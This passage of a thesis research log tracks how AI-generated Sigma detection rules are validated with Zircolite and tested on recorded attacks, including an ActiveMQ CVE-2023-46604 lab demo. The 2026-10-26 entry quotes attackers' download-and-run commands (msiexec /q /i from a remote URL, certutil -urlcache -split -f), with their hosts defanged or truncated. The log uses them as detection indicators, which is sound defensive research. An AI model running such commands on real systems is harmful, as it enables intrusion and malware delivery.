conversion failures, unsupported rules and wrong-telemetry cases apart from zero-match results); then the gold rules on
the 12 CVE-matched pairs (a pair counts only if the expert's rule fires).

## 2026-10-19 — Zircolite validation on SigmaHQ's recordings: the plan (fixed before the first pass)

**User:** "push it and write the validation plan". **Question it answers** (the professor's first question): when
Zircolite says a Sigma rule fires, or does not fire, on a recording, can we believe it? **Nothing below has been run;
the tool is built after this entry, tests first.** Known beforehand, disclosed: one of the 138 cases (Bitsadmin
download, `d059842b`) was run at setup — 1 match, as expected — and its recording is also one of Zircolite's own
test files.
**Known answers:** SigmaHQ's `regression_data` in our copy of SigmaHQ (`data/sigma` at `dc38804`, 2026-02-16): **138
recordings**, each an EVTX file naming **one rule** by id and the number of events it must match (`match_count`: 1 in
114; absent in 24 = at least 1). All 138 are **Sysmon** recordings (process creation 87, registry 30, file 14, process
access 2, image load 2, other Sysmon 1, emerging threats 2). The same set validated our own matcher (first pass 132 of
136; 2 recordings had no JSON — Zircolite reads the EVTX itself, so all 138 can be evaluated).
**Tool:** `eval/validate_zircolite.py`, run with this repository's Python; it calls Zircolite's own Python as a
separate program (no new dependency here). Each recording is run **on its own, with its own rule only**. Fixed
settings, Zircolite's documented ones for Sysmon logs: `--pipeline sysmon --pipeline windows-logsources`,
`--flatten-backend cython`, `--limit -1` (no result dropped), `ZIRCOLITE_NO_CACHE=1`, no rule-status, level or tag
filter, a fresh output and log file per run. Recorded with the results: Zircolite's commit and version, the SHA-256 of
its `uv.lock`, the settings, SigmaHQ's commit. Output `eval/results/zircolite_validation.jsonl`.
**Verdicts (same definition as our matcher's):** **agree** = the rule converted and the number of matching events
equals `match_count` (at least 1 when absent); **disagree** = converted, any other number (0 included); listed apart
with the reason: **not converted** (Zircolite's log reports the rule skipped as invalid or failed), **tool error** (exit
code not 0, or no output file), **rule not found**. The first pass's rate is reported as is.
**Pass rule:** Zircolite may score rules only if every converted recording agrees, or each disagreement is examined
and explained **by the recording** (for example `match_count` undercounting, each extra event satisfying the rule as
written — as with our matcher's 4), never by Zircolite missing or misreading an event the rule matches. A miss that
cannot be explained this way fails the validation for that log source until understood. A rule that does not convert
names a construct Zircolite cannot run: our rules using it are reported **"not evaluable", never "did not fire"**.
Any change of settings after the first pass is a new log entry, with both rates reported.
**Cross-checks (descriptive):**
1. **Against our matcher**, recording by recording on the 136 with JSON: same count; and the same events (the
   EventRecordIDs each one matched). Prediction written now: on the 4 recordings where our matcher found more events
   than `match_count`, Zircolite finds the same events.
2. **Off-target:** each recording run once with all 138 rules; the (rule, recording) pairs with at least one match,
   set against our matcher's 45 pairs (both / Zircolite only / ours only). If Zircolite merges rules with identical
   logic (it runs them once under one title), the tool records it.
**What a pass lets the thesis claim:** with its documented Sysmon settings, Zircolite reproduces SigmaHQ's own expected
results on N of 138 recordings and agrees with an independently built matcher on M of 136. **Limits to keep saying:**
validated on **Sysmon recordings only**; rules for other channels (e.g. the Security log) rely on mappings this does not
exercise — results on them are reported as outside the validated scope unless a later, separately planned check covers
them. It checks that Zircolite applies a rule correctly, not that a rule is good.
**Runs on the laptop only** — no Spark, no VPN; expected to take minutes.

## 2026-10-19 — Evaluation scope: Windows and Linux attacks only (user decision)

**User:** "I want to focus only on windows and linux attacks. Nothing related to the web" → asked whether that meant
the recorded-log work or the whole evaluation → "the whole evaluation, Windows and Linux".
**Definition (fixed now):** a case is **in scope** when its expert (gold) rule's log source names `product: windows` or
`product: linux` (the manifest's log source, as `load_cases` reads it). Out: web (`category: webserver` or `proxy`,
no product) and every other source (network, firewall, cloud, identity, macOS, …). The boundary is clean in our corpus:
no Windows or Linux rule reads a web server or proxy log. The assistant itself is unchanged: it still takes any report;
only what is scored changes. "Web" here means web attacks; web search inside the pipeline is a separate matter (already
off in evaluations).
**Counts (ad hoc, to be redone by a committed tool before citing):** 303 cases → **220 in scope** (Windows 201, Linux
19); out: web 71 (web server 54, proxy 17), other 12. By set: tuning 60 → 42 in scope (39 + 3); held-out 60 → 45
(40 + 5); confirmation set 2 → 44 (40 + 4); confirmation set 3 → 43 (41 + 2); cases in no set yet: 63 → **46 in
scope** (41 + 5), never run by any arm.
**What it changes, disclosed:** earlier results stay as reported (all report types); re-scoring past runs on the new
scope is post-hoc and labelled so. Log-source scores may rise just from fewer possible answers, so the chance
baselines are recomputed on the in-scope cases before any comparison. Linux is small (19 cases, 3 in tuning) — its
results will be descriptive. Recorded-log testing (R11) is unaffected except that one of the 12 CVE pairs (a network
log rule) drops out; Linux recordings would need a separate public dataset (download needs the user's approval).
**Proposed implementation (not built; tests first, after the user's go):** `eval/scope.py` (`in_scope(case)` and the
counts above, committed); a `--scope windows-linux` option in `run_eval.py` (runs only in-scope cases — also less
Spark time, 42 instead of 60 per tuning run), in `summarise.py` and `compare_arms.py` (re-score saved runs on the
subset, labelled post-hoc), and in the null-baseline tool. **Open for the user:** which cases from now on —
recommended: the tuning set's 42 in-scope cases (comparable with every past tuning run) for development, and the 46
never-run in-scope cases kept for the final confirmation.

## 2026-10-19 — Evaluation scope: cases chosen, `--scope windows-linux` built, chance re-measured

**User:** "push it and go with your recommendation" → development on the tuning set's in-scope cases; the final
confirmation on never-run in-scope cases.
**Built (tests first — `tests/test_scope.py`, 11; they failed on the missing module; two planted bugs — the scope
applied before the sample, a rule paired with itself — failed 3 of them, then restored; 950 tests pass):**
`eval/scope.py` (`in_scope`, `keep`, `null_baselines`, and a summary of counts and baselines); `run_eval.py
--scope` (new `select_cases`: the seed-0 sample, then the scope, then `--limit`; the scope recorded in each row's
config); `summarise.py --scope` (scores the in-scope rows against the scope's chance; says POST-HOC when the run was
not made with that scope; `SCOPE_NULL_BASELINES` copied from `scope.py`'s output); `compare_arms.py --scope` (same
label); `draw_heldout.py --scope … --n 0` (every never-run in-scope case, rule-id order). Without `--scope` every
tool behaves as before.
**Committed counts (`eval/scope.py`):** corpus 303 → in scope **220** (Windows 201, Linux 19; web 71, other 12);
tuning 42 (39 + 3); held-out 45 (40 + 5); confirmation set 2 44 (40 + 4); confirmation set 3 43 (41 + 2); **never run
(in no result file) 121 → 87 in scope (80 + 7)**. **Correction:** the earlier entry today said 46 never-run in-scope
cases — the ad hoc count wrongly treated confirmation set 3 as used. No result file anywhere (this repository or
any worktree) holds a set-3 case: it was drawn and committed (`2ece908`) but never run. The final set is not drawn
yet; it is drawn once, with `draw_heldout.py --scope windows-linux --n 0`, when a confirmation run is planned.
**Chance, re-measured (every gold rule against every other, ordered pairs):** whole corpus (303; 91,506 pairs): log
source 0.180, ATT&CK F1 0.119, detection F1 0.154 — close to Change 4's 0.173 / 0.092 / 0.133 (one random pair per
rule, 341 rules). **Scope windows-linux (220; 48,180 pairs): log source 0.278, ATT&CK F1 0.048, detection F1 0.234.**
**Post-hoc re-scoring on the scope (descriptive; runs made before the scope existed):**
- Held-out final run (`heldout_final60`, the Phase 2 confirmation): 45 of 60 rows in scope; **S3 13/41 = 0.317 vs
  chance 0.278, one-sided p = 0.343** (17/41 needed). On all report types it was 25/55 vs 0.173. So the web cases
  carried much of the held-out log-source result.
- Latest tuning run (`c53_tuning60`): 42 rows; S1 1.000; **S3 15/42 = 0.357, p = 0.165**; S4 0.103 (chance 0.048);
  S5 0.284 (chance 0.234); verdict CITABLE.
- `compare_arms --scope` on `c51` vs `c53`: 42 cases, S3u 0.357 both; S5u −0.042 [−0.094, +0.003].
**What it means, plainly:** on Windows and Linux attacks the pipeline's first-rule log source is not shown to beat
chance on these samples (n 41–42). Phase 2's claim stays as it was made (all report types, pre-registered); the
narrower scope is a disclosed limitation (CH7 59) and the reference point for new work. Notes: CH5 (scope section),
CH7 59; the action plan's decisions log already holds the scope decision.

## 2026-10-19 — User: the by-report-type split stays out of the thesis; exact agreement is not the goal

After the ad hoc split by report type (held-out, final Phase 2 pipeline, uncommitted script: web cases score higher
on every agreement score — and have far higher chance — and the held-out log-source gain came from web reports),
the user: "I don't want to put this numbers on the thesis. I will justify that for testing I switched to only
windows/linux logs because those were the ones I could recreate. Also, I think we should [not] worry to much like on
having exactly the same rule as the human, that doesn't actually mean it doesn't work". So: no committed tool for the
split and no number from it cited; the scope's stated reason is testability on recorded logs (wording suggested:
"the attack types with recorded logs to test on" — the recordings are public, not recreated by us); agreement scores
stay as they are, and the weight moves to whether rules fire on recorded attacks (R11). The post-hoc scope re-scoring
of the earlier entry (held-out S3 13/41) stays in the log and CH7 59 as recorded.

## 2026-10-19 — R11.3 Zircolite validation: tool built (before the first pass)

`eval/validate_zircolite.py`, as planned (log: "Zircolite validation … the plan"). Tests first —
`tests/test_validate_zircolite.py`, 16 (they failed on the missing module; two planted bugs — the colour markup left
in Zircolite's log line, the "not converted" branch removed — failed 2 of them, then restored); 966 tests pass. It
runs Zircolite as a separate program (`../Zircolite/.venv/bin/python -m zircolite`, `ZIRCOLITE_NO_CACHE=1`, settings
`--pipeline sysmon --pipeline windows-logsources --flatten-backend cython --limit -1`), one recording with its own
rule, then each recording with all the recordings' rules (off-target); reads Zircolite's own log for the conversion
(converted / skipped / failed / loaded) and its detections file (count, EventRecordIDs); our matcher run on the same
recording's JSON for the cross-check, by EventRecordID (`rule_matcher.load_raw_events` added — `load_events` now
calls it, behaviour unchanged). The first output row records Zircolite's commit and version, its `uv.lock` SHA-256,
the settings and SigmaHQ's commit. A 3-recording check into a scratch folder (not the result) ran end to end, ~1 s per
run. Next: the first pass on all 138 → `eval/results/zircolite_validation.jsonl`.

## 2026-10-19 — R11.3 Zircolite validation: first pass — PASSED (134 of 138; the same 4 as our matcher, same events)

`eval/validate_zircolite.py` (`48718e4`) → `eval/results/zircolite_validation.jsonl` (first row: Zircolite v4.6.0 @
`c32f2ef`, `uv.lock` SHA-256 `182fbe57de912d92…`, settings, SigmaHQ @ `dc38804`). Laptop only.
**Result, first pass, no fix:** 138 recordings — **all 138 rules converted; agree 134, disagree 4 → 134 of 138**. No
"not converted", no tool error, no rule missing. The 4 disagreements are **the same 4 as our matcher's** (log
2026-10-04): `0b9ad457` AnyDesk artefact 3 (expected 1), `8fbf3271` Cred Dump tools dropped files 3, `45e112d0` IE
security zones 3, `c7dcacd0` disable administrative share 2 — each extra event satisfies the rule as written
(examined then), i.e. the recordings' `match_count` undercounts.
**Cross-check with our matcher (independently built, on SigmaHQ's JSON copies):** same number of events on **136 of
136**, **same events (EventRecordID) on 136 of 136**. The prediction written in the plan — on the 4 recordings where our
matcher found more than `match_count`, Zircolite finds the same events — held, **4 of 4**. The 2 recordings without a
JSON copy (`8f3ab69a`, `9c226817`), which our matcher could not evaluate, agree (1 of 1 each).
**Off-target (descriptive):** each recording with all 138 rules: Zircolite 42 (rule, recording) pairs, our matcher 45;
**all 42 in both**; 3 only ours — `33efc23c` (`registry_set`) on a registry-delete recording, `bef37fa2`
(`process_creation`) on a file-event recording, `d645ef86` (`registry_delete`) on a registry-set recording: rules
matching an event of another type, which our matcher allows by design (it does not apply the log source) and
Zircolite's Sysmon mapping excludes (it adds the event type). No all-rules run merged or dropped a rule (loaded =
converted in all 138).
**Verdict under the plan:** every converted recording agrees, or its disagreement is explained by the recording (the 4,
with the same events found by two independent tools) → **Zircolite may score rules — on Sysmon recordings, with these
settings**. Answer to the professor's first question: on SigmaHQ's own known-answer recordings Zircolite reproduces
the expected result in 134 of 138, the other 4 being recordings that hold more qualifying events than stated, and it
matches an independently built evaluator event for event. Limits kept: Sysmon only (other channels not exercised);
it checks that a rule is applied correctly, not that it is good. Notes: CH5 ("Zircolite, validated on the same
recordings"); action plan R11.3 [x].
**Next (R11.4):** the expert rules on the 11 Windows CVE pairs from the inventory (a pair counts only if the expert's
rule fires) — the measures and the log-source/channel handling to be fixed in the log before running.

## 2026-10-19 — R11.4 the CVE pairs: the plan (fixed before any tool or run)

**User:** "push it and write the R11.4 plan". **Question:** where a public recording holds the same CVE as one of our
reports, does the expert's rule fire on it — and then, does ours? Identifiers and counts only; nothing here describes
what a recording contains beyond its channels and the events a rule matched.
**Pairs (from `eval/results/evtx_inventory.json`, `1083ff5`):** 12 reports match a recording by CVE; **11 in scope**
(one, `7b33baef`, has a network-log expert rule — out). **22 (report, recording) pairs**; the PrintNightmare
recordings are shared by 4 reports (`02fb90de`, `2131cfb3`, `5b2bbc47`, `ba6b9e43`), so pairs are not independent and
results are also given per CVE. Expert rules' log sources: 8 by category (Sysmon-mapped: process creation 3, image
load, file event, file delete, registry set, registry event), 3 by service (System 2: `44bbff3e`, `e80a0fee`;
Application 1: `e5f66e87`) — **the service ones read channels the Zircolite validation did not exercise** and are
labelled "outside the validated scope" wherever they appear.
**Settings:** exactly the validated ones (R11.3): Zircolite v4.6.0 @ `c32f2ef`, `--pipeline sysmon --pipeline
windows-logsources --flatten-backend cython --limit -1`, no cache; one rule per Zircolite run.
**Step A — the expert's rule on each pair (offline, laptop):** per pair: converted or not; events matched and their
EventRecordIDs; the recording's channels (event counts per channel, from Zircolite's flattened events; only counts
kept). Each pair is **usable** (the rule converted and fires on ≥ 1 event) or listed apart: **silent, its channel
present** (the recording holds events of the channel the rule reads but none match — it does not show what the expert
targeted), **silent, its channel absent** (cannot be tested), **not converted**, **tool error**. A report is usable
when ≥ 1 of its pairs is. Step A's result is logged before Step B is planned in detail or run.
**Step B — our rules on the usable reports only (needs the Spark):** today's pipeline (main, recorded commit;
`--no-web-enrich --scope windows-linux`, `run_resilient`), **k = 3 runs per report**, on a manifest subset of the
usable reports written once and committed before the run; one request at a time. Each of our valid rules is run on
its report's usable recordings with the same settings, one rule per run. **Measures, per report and run:**
- **primary — caught the expert's events:** at least one of our rules matches at least one event the expert's rule
  matched on the same recording;
- secondary — fires at all on the usable recordings (any event); and the same for the first rule only;
- our rules that do not convert are counted apart as "not evaluable", never as misses; misses are sorted into "our
  rule reads a channel the recording does not have" vs "channel present, no match";
- reported per report as hits in k runs (0–3), and per CVE. **Descriptive only — no statistical test** (≤ 11 reports,
  most sharing one CVE). Noise (how many unrelated recordings each rule fires on) is R11.5, planned apart.
**Disclosed now:** 3 of the 11 reports had never been run (`44bbff3e`, `e80a0fee` from confirmation set 3, and
`e5f66e87`); if Step B runs them they leave the pool of never-run in-scope cases (87) for the final confirmation (the
draw excludes any case in a result file). The recordings come from other people's reproductions of the CVE, which
may use a different exploit or stage than the report — the expert-fires-first rule is there for that. A hit shows
the rule fires on a recorded attack; it does not show the rule is quiet on normal activity (R11.5, and a benign log
set later).
**Tool:** `eval/cve_pairs.py`, tests first, committed before Step A runs.

## 2026-10-19 — R11.4 Step A: tool built (before running)

`eval/cve_pairs.py`, as planned. Tests first — `tests/test_cve_pairs.py`, 10 (they failed on the missing module; two
planted bugs — every silent rule labelled "channel present", the census run inside Zircolite's folder — failed 3 of
them, then restored); 976 tests pass. Per pair: a **detection** run with exactly the validated settings (the expert's
rule alone, cwd = Zircolite's folder) and a **census** run (same plus `--no-event-filter --dbfile -sr`, in a scratch
folder, so Zircolite's own folder stays untouched): event counts per channel from the saved database (counts only),
the channels and event IDs the converted rule reads from the saved ruleset. Labels as planned; "outside the validated
scope" = the rule reads any channel other than Sysmon's (or names none). Rows key the report as `report`, not
`rule_id`, so the held-out draw does not count these reports as run (a test checks it). Output
`eval/results/cve_pairs_stepA.jsonl`. Next: run it.

## 2026-10-19 — R11.4 Step A result: the expert's rule fires on 0 of 22 CVE pairs (the telemetry does not match)

`eval/cve_pairs.py` (`f34469b`) → `eval/results/cve_pairs_stepA.jsonl`; Zircolite v4.6.0 @ `c32f2ef`, validated
settings. All 22 detection runs and 22 census runs exited 0; all 22 expert rules converted.
**Result: usable pairs 0 of 22; usable reports 0 of 11.** Labels: **silent, channel absent 17**; **silent, channel
present 5** — and in those 5 the recording holds no event of the type the rule reads (rule events present: 0 each).
**Why (census, counts only):** the expert rules read Sysmon in 8 of 11 reports (event IDs 1, 7, 11, 12–14, 13, 23), the
System log in 2 (`44bbff3e`, `e80a0fee`) and the Application log in 1 (`e5f66e87`). Of the **10 distinct recordings,
only 1 holds any Sysmon event**, and none of the types these rules read; 5 hold Security-log events, the others
print-service, PowerShell, System or Application channels, none with the event IDs the service rules read. So the
public recordings of these CVEs were captured with other telemetry (mostly the Security log) than the one the SigmaHQ
experts wrote their rules for (mostly Sysmon). Not a Zircolite fault: every rule converted, and the census reads the
recordings' own channels.
**Under the plan:** no report is usable → **Step B is not run** (no Spark time; the 3 never-run reports stay unused).
Nothing is concluded about our rules. **What it means for the thesis:** matching a public recording to a report by
CVE is not enough — the recording must also carry the telemetry the rule reads; with these two collections the
report-level route (PoC → our rule → recorded attack) gives no testable pair. Remaining routes, for the user to choose:
technique-level tests on the collections' Sysmon recordings (how many exist is not yet counted), another public
dataset recorded with Sysmon, the Security-log mapping (`windows-audit`, not validated — SigmaHQ's known answers are
Sysmon only), or the lab (Sysmon logging; the user and the lab). Notes: CH7 60; action plan R11.4.

## 2026-10-23 — Real-log demo (fodhelper + ActiveMQ): the chain works; real logs expose over-broad rules that similarity scoring cannot

**First end-to-end demonstration of report → assistant rule → recorded attack → Zircolite.** The user detonated the
attacks in their own Windows 10 VM (their lab, their action) and exported the Sysmon logs as EVTX; the assistant and
Zircolite ran here. A **demonstration**, not a scored eval run: the rules came from the live web-app pipeline, and the
recordings are user-generated, so the numbers below are illustrative and labelled so. Artifacts local in `EVTX
Examples/` (gitignored); recordings are lab captures, kept out of the public repo.

**Sanity check — fodhelper (T1548.002):** the user's own May rule (`fodhelper.exe` → `cmd.exe`) run with Zircolite
(validated settings) on a fresh recording (`sysmon.evtx`, 9,718 events): **fired 12 times**, every match
`fodhelper.exe`→`cmd.exe`. Confirms the whole chain works on a Sysmon recording the user controlled — the telemetry
the public CVE recordings lacked (R11.4).

**The real test — ActiveMQ CVE-2023-46604:** input was an **independent** analysis blog (Rapid7
`ra-cve-2023-46604-analysis`), not the attack recipe, to avoid circularity. The assistant (`/analyze`, qwen3-coder,
270 s) generated **4 rules**. Zircolite (validated settings) on the user's recording
(`activemq-cve-2023-46604-sysmon.evtx`, 17,691 Sysmon events — EventID 1/5 only, **no network events captured**):
- Rule 1 (network, DestinationPort 61616) and Rule 4 (C2, network): **0** — the recording captured no Sysmon network
  events (EventID 3), so they could not fire. Capture limitation, not rule logic.
- Rule 2 (`msiexec` MSI): **14** — but the selection is a loose OR on `CommandLine|contains` `msiexec` / `/q /i`, so
  it matches all msiexec including the normal service (`msiexec /V`). It did flag the suspicious `msiexec -Embedding`,
  but is not specific.
- Rule 3 (priv-esc/lateral: `CommandLine|contains` `certutil`/`-urlcache`/`-split`/**`-f`**): **1,470** — a
  false-positive storm. `-f`, matched case-insensitively, hits `-ForceV1` (conhost) and `--enable-features` (Edge),
  flagging ~1,470 benign processes.

**Reading it straight:** the assistant identified the right behaviour (msiexec executing a malicious MSI is the real
post-exploitation step for this CVE), and all 4 rules are valid Sigma, but on real logs they ranged from un-fireable
(network, not captured) to dangerously broad (rule 3). **"It fires" is not the bar — rule 3 fires on everything.**
**The thesis point:** rule 3 uses `CommandLine` exactly as a human rule would, so it would score fine on detection-field
agreement (S5) — yet it is useless. **Real-log testing with Zircolite exposed in 0.02 s a failure the entire
paper-based (similarity) evaluation cannot see.** This is the strongest argument for the recorded-log direction.

**Next (path 2, user wants it; tomorrow):** use the assistant's analyst-review/correct step (Change 46) to tighten
rule 2/3, re-test on the same recording, and show specific detection of the malicious msiexec with the noise gone —
demonstrating human-in-the-loop correction *and* real-log validation in one story. Also: enabling Sysmon network
logging in the VM would let the network rules be tested.

## 2026-10-26 — Real-log demo, where the ActiveMQ rules came from: web search was on; the Metasploit page was read but nothing from it reached the rules; rules 2 and 3 came from two web pages, not the blog

**Correction to the 2026-10-23 entry (real-log demo).** That entry says the ActiveMQ input was "an independent
analysis blog … not the attack recipe, to avoid circularity", and that "the assistant identified the right
behaviour". Checked today against the run's own saved record (`data/sessions.json`, session `0832d618`,
`pipeline_metadata.web_enrichment`; local, gitignored), read directly, no new code. `[DEMO]`, descriptive.

- **Web search was on** (the web app has it on; every evaluation run has it off). One query (`CVE-2023-46604 Rapid7
  Analysis: CVE-2023-46604 exploit detection indicators of compromise`), 5 results: the blog itself (dropped as the
  case's own page) and **4 pages read**: Rapid7's post on exploitation seen in the wild, Huntress's post, a copy of
  the Rapid7 post on another site, and **the Metasploit Framework module for this CVE** (its GitHub page). **The user
  ran the attack in their VM with that Metasploit module** (user, 2026-10-26).
- **Nothing from the Metasploit page was passed on.** The digest proposed 10 items: **8 kept, all from the Rapid7
  in-the-wild post (2) or Huntress (6)**, none from the Metasploit page or the copy; 2 dropped (no string found in
  their page), plus one string dropped from a kept item. Only kept items are appended to the text the attack-vector
  and analysis stages read (`stage_web_enrich.py`). The Metasploit link is in all 4 rules' `references` because
  `stage_generate.py` hands the rule writer every input page and every page the web step read, and the prompt asks
  for all of them. Not ruled out: the model knowing the module from its training.
- **Rules 2 and 3 came from the web pages, not the blog.** Rule 2's `msiexec` / `/q /i` matches the string kept from
  the Rapid7 in-the-wild post (`cmd.exe /c "start msiexec /q /i hxxp://…/m4.png`). Rule 3's `certutil` / `-urlcache` /
  `-split` / `-f` are the four words of one string kept from Huntress (`certutil -urlcache -split -f http://…/x86.exe`),
  split into an OR so that any one word fires: the 1,470. Neither string is in the blog: the digest drops strings the
  report already contains, and the web search's copy of the blog (19,083 characters, `data/web_cache.jsonl`) contains
  neither `msiexec` nor `certutil`.
- **The corrected reading:** the input was not the attack tool, and the tool's page did not shape the rules. But the
  rules came from the blog **plus** two posts on attacks seen in the wild, and they target what those attackers did
  after exploitation (an MSI run by msiexec, certutil downloads). The recording is of the Metasploit module; whether
  it contains those behaviours was not checked. "The right behaviour" holds for the in-the-wild attacks only.
- **Two more readings from the rule files (not tested):** rule 4's detection is **only `DestinationPort: 80`**,
  although its description promises "known C2 domains and IP addresses"; once network events are captured it would
  match any connection to port 80. Rule 2's `msiexec -Embedding` (called suspicious on 10-23) is also how the Windows
  Installer service runs ordinary installs; none of the 14 matches is shown to be the attack.
- **Also:** "context for the analyst" (why web search stays in the app, 2026-10-18) does not keep it out of the rules.
  In the app its kept findings go to the stages that write them (on 2026-10-18 the rules used 167 web strings).
- Updated: CH5 demo note; the user's meeting notes (local). No scored result changes.

## 2026-10-28 — Real-log demo, re-runs of 2026-10-27: the same blog gave 3 different rules (first split at the attack-vector step, temperature 0); two other inputs; 0 of 11 new rules matched the attack

`[DEMO]`, descriptive. Three runs the user made in the web app on 2026-10-27 (version 1, no corrections), read from
the saved record (`data/sessions.json`, sessions `2d9fa751`, `c2e969ab`, `751a5dfc`; local, gitignored), no new code.
Each run's rules saved as YAML under `EVTX Examples/` (gitignored) and run with Zircolite (validated settings) on the
same recording as 10-23 (17,691 Sysmon events; process events only, no network events captured).

**1. The same blog as 10-23 (Rapid7 analysis), `2d9fa751`: 3 rules, all `network_connection` reading
`NetworkPayload`, a field Sysmon network events do not have → 0, 0, 0** (10-23's run: 4 rules → 0, 14, 1,470, 0).
Where the two runs split:
- Web search came from the saved search: the same 4 pages read and the same 8 findings kept. The PoC result is
  identical.
- **The first difference is the attack-vector step (temperature 0): 5 of its 16 fields are worded differently.**
- Then the analysis: 22 vs 20 indicators, 6 of 10 ATT&CK techniques shared; the same first log source
  (`network_connection / windows`).
- Then rule writing (temperature 0.3): 4 rules → 3.
- Not proven: identical page text on both days (the 10-23 run did not save the fetched page). The PoC and digest
  steps, which read the page, gave identical output.

This fits what is measured: temperature-0 answers change between sessions on the server, and two runs of identical
code on frozen inputs disagree on 16 of 60 reports, growing down the chain (CH6 6.0c); rule writing runs at 0.3 and
review at 0.2 (CH7 15).

**2. Rapid7's post on attacks seen in the wild (ETR) as input, `c2e969ab`.** Web search read Huntress,
glassportal.io, advens.com and activemq.apache.org (not the Metasploit page); 5 findings kept, all from Huntress.
**6 rules; 1 fired: rule 6 (`java.exe` with `ActiveMQ` in the command line), 2 matches — both the ActiveMQ server
starting (`activemq.bat console`, `activemq.bat start`), not the attack.** The other 5: 0. From the rule files: rules
1 and 4 use fields Sysmon does not record for those events (`NetworkPayload`; `Hashes` on file events), rule 5
matches defanged addresses (`172.245.16[.]125`) that never occur in a log, and rules 2–3 encode the in-the-wild
campaign's exact msiexec command (none in the recording). More specific than 10-23's rules (no false-positive storm),
but tied to another campaign's indicators.

**3. The Metasploit module's own documentation page (GitHub) as input, `751a5dfc` — circular: the tool the user
attacked with.** Web search read the module's source page, Rapid7's module page, a Metasploit pull request, an
unrelated GitHub pull request and an Arctic Wolf post; 7 findings kept, 2 from the module's source page and 5 from the
unrelated pull request (its saved copy holds no Sigma rule text: no `logsource:` or `detection:`). **2 rules → 0, 0:**
a network rule (port 61616, `Image` contains `activemq`, private addresses excluded) and a process rule
(`CommandLine` contains `ClassPathXmlApplicationContext` or `ExceptionResponse`; neither string is in any command line
of the recording).

**Reading:** across the three re-runs, **0 of 11 rules matched an attack event**; the only matches were 2 benign
server start-ups. Two kinds of failure recur: rules that cannot fire on Sysmon as written (fields Sysmon lacks,
defanged indicators, packet contents), and rules tied to the input's specifics (another campaign's command, files and
addresses). Even the circular input (the attack tool's own documentation) gave nothing that fired. SigmaHQ has no rule
for this CVE in our copy, so there is no expert rule to compare on this recording. Not a rate: 3 runs, 1 recording,
no network events captured. No scored result changes.

## 2026-11-03 — Housekeeping: cited run results committed; the lab folder sorted (paths in earlier entries changed)

- **Committed (`656a0f1`) the 9 run-result files the log cites but that were only on disk:** `c45A_tuning60`,
  `c45B_tuning60`, `c48A_tuning60`, `c48B_tuning60`, `c50_tuning60`, `c51_tuning60`, `c53_tuning60`,
  `q36think_tuning60`, `web_tuning60`. Scanned first: no lab details or keys; the only key-like string is the dummy
  `apikey=asdasd` quoted from a public exploit; the local home-folder path appears in `config.web_snapshots.path`, as in
  five files already committed. `baseline60.2026-09-13.jsonl` and `smoke.jsonl` stay uncommitted, as decided earlier
  (uncited).
- **`EVTX Examples/` (local, gitignored) sorted into `recordings/`, `rules/`, `results/`.** File names are unchanged;
  folder names changed, e.g. `ActiveMQ Generated Rules/` → `rules/activemq-2026-10-23-analysis-blog/`. The full map is
  in `EVTX Examples/README.md`. The paths in the entries of 2026-10-23, 2026-10-26 and 2026-10-28 are the old ones.
- Outside the repository (the user's `Projects` folder): papers and early material moved to `Thesis-Materials/`, old
  projects to `Old-Projects/`; nothing in this repository referred to them.

## 2026-11-03 — Plan R12: Hayabusa as a second rule engine, and the same-system test (Dr. Simon, 2026-10-28)

**Why.** Dr. Simon (meeting 2026-10-28, via the user) asked that the rules be tested with Hayabusa on the system the
attack ran on; the user used Hayabusa in the May demo on that Windows 10 VM. A second, independent engine also
strengthens every real-log result: the same rules on the same recording through two tools. What the docs say
(read 2026-11-03, not yet run): Hayabusa 4.3.1 (2026-10-28, AGPLv3) runs Sigma rules but does not translate the
abstract `logsource` itself; Yamato Security's `sigma-to-hayabusa-converter` (GPL-3.0; only `ruamel.yaml`) adds the
log channel and event ID and writes a Sysmon copy and a built-in-log copy (Security 4688, fields renamed) of each rule.
By default Hayabusa can skip rules silently (scan wizard; a channel filter; deprecated, unsupported and noisy rules),
so the flags are pinned in R12.1 before anything is counted.

**Steps (R12 in the action plan):**
1. **R12.1 Install** (user approved the downloads 2026-11-03): Hayabusa 4.3.1 for the Mac and the converter, outside
   the repository with their own environments; the same Hayabusa version on the VM. Read the real flags from the
   tools; write the exact settings here before R12.2.
2. **R12.2 Validation, as R11.3 did for Zircolite.** Each of SigmaHQ's 138 recordings (`regression_data`) with the
   converter's Sysmon copy of the rule it names. **Agree** = Hayabusa's count equals the stated `match_count` (at least
   1 when absent). A rule the converter skips is reported as "not converted", not as a disagreement. **Pass** =
   Hayabusa matches the same events as Zircolite (by Windows event record number) on every recording where both
   produce output, and it agrees with SigmaHQ's counts on at least as many converted recordings as Zircolite did (134 of
   138); every other difference is listed with its cause. A committed tool, tests first.
3. **R12.3 `[DEMO]`** The 16 saved rules (fodhelper + the four ActiveMQ sets in `EVTX Examples/rules/`), converted, on
   the two recordings; per-rule counts and events compared with Zircolite's (12; 0 · 0 · 14 · 1,470; …).
4. **R12.4 `[DEMO]`, required: the same-system test.** The user runs Hayabusa 4.3.1's live analysis on the VM, as
   Administrator, with the same converted rules, and brings back the result file. Compared with R12.3 by event record
   number. The live logs keep growing after the 10-23 export, so matches after the export's last record are reported
   separately, not as a disagreement.
5. **R12.5 `[DEMO]`** Hayabusa's own rule pack (its curated SigmaHQ and Hayabusa rules) on the ActiveMQ recording: do
   the experts' rules catch the attack the user ran? A reference point for the 0 of 11 of 2026-10-28.

Hayabusa numbers count only after R12.2 passes; R12.3–R12.5 are demonstrations. **R13 (ablation, user 2026-11-03):**
planned after R12.

## 2026-11-03 — R12.1 done: Hayabusa 4.3.1 and the converter installed; settings pinned before R12.2

- **Hayabusa 4.3.1** for the Mac (`hayabusa-4.3.1-mac-aarch64.zip`, 47,893,989 bytes, SHA-256
  `cabffad2…4cec`, equal to the digest GitHub publishes for the release), in `Projects/Hayabusa/` outside the
  repository. Its own rule pack: `rules/` at hayabusa-rules commit `97b3fd90c` (2026-10-28), 5,019 rule files. The VM must
  run the same version (`hayabusa-4.3.1-win-x64.zip`, SHA-256 `e4196a5e…8ddb`).
- **Converter:** `sigma-to-hayabusa-converter` at commit `7999fa1` (2026-10-25) in `Projects/`, its own environment:
  Python 3.14.6 and `ruamel.yaml` 0.18.5, the version its lock file pins (its only dependency; no Poetry).
- **Settings (pinned):** `dfir-timeline -f <evtx> -r <rules> -w -p verbose -t jsonl -o <file> -C -U` (`-l` instead
  of `-f` on the VM). `-w` turns off the scan wizard; the `verbose` profile gives `RuleTitle`, `RuleID`, `RuleFile`
  and `RecordID`. The converted rules name their channel, so `-A` is not used; whether `-D`/`-u`/`-n` are ever needed is
